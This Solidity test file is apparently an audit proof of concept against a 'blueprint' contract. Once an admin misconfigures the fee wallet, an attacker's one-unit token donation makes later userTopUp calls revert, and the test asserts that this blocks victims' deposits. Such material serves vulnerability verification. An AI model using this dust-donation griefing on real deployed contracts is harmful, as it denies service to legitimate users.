// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9117_L08_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC);
    address constant VICTIM1 = address(0xB0B1);
    address constant VICTIM2 = address(0xB0B2);

    function _setup() private {
        // admin misconfiguration: fee wallet is the blueprint itself
        blueprint.setFeeCollectionWalletAddress(address(blueprint));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(ATTACKER, 1);
        mockToken.mint(VICTIM1, 1000e18);
        mockToken.mint(VICTIM2, 1000e18);

        vm.prank(VICTIM1);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(VICTIM2);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _attacker(ATTACKER);
        _victim(VICTIM1);
        _victim(VICTIM2);
        _setup();

        // probe before: legitimate userTopUp must succeed
        vm.prank(VICTIM1);
        (bool okBefore,) = _probe(
            "userTopUp",
            address(blueprint),
            abi.encodeWithSignature("userTopUp(address,uint256)", address(mockToken), 100e18)
        );
        assertTrue(okBefore, "before probe failed");

        // attack: dust donation to the blueprint
        vm.prank(ATTACKER);
        mockToken.transfer(address(blueprint), 1);

        // probe after: fresh userTopUp claimed to now revert
        vm.prank(VICTIM2);
        (bool okAfter,) = _probe(
            "userTopUp",
            address(blueprint),
            abi.encodeWithSignature("userTopUp(address,uint256)", address(mockToken), 100e18)
        );
        assertFalse(okAfter, "userTopUp not blocked by dust");
    }
}
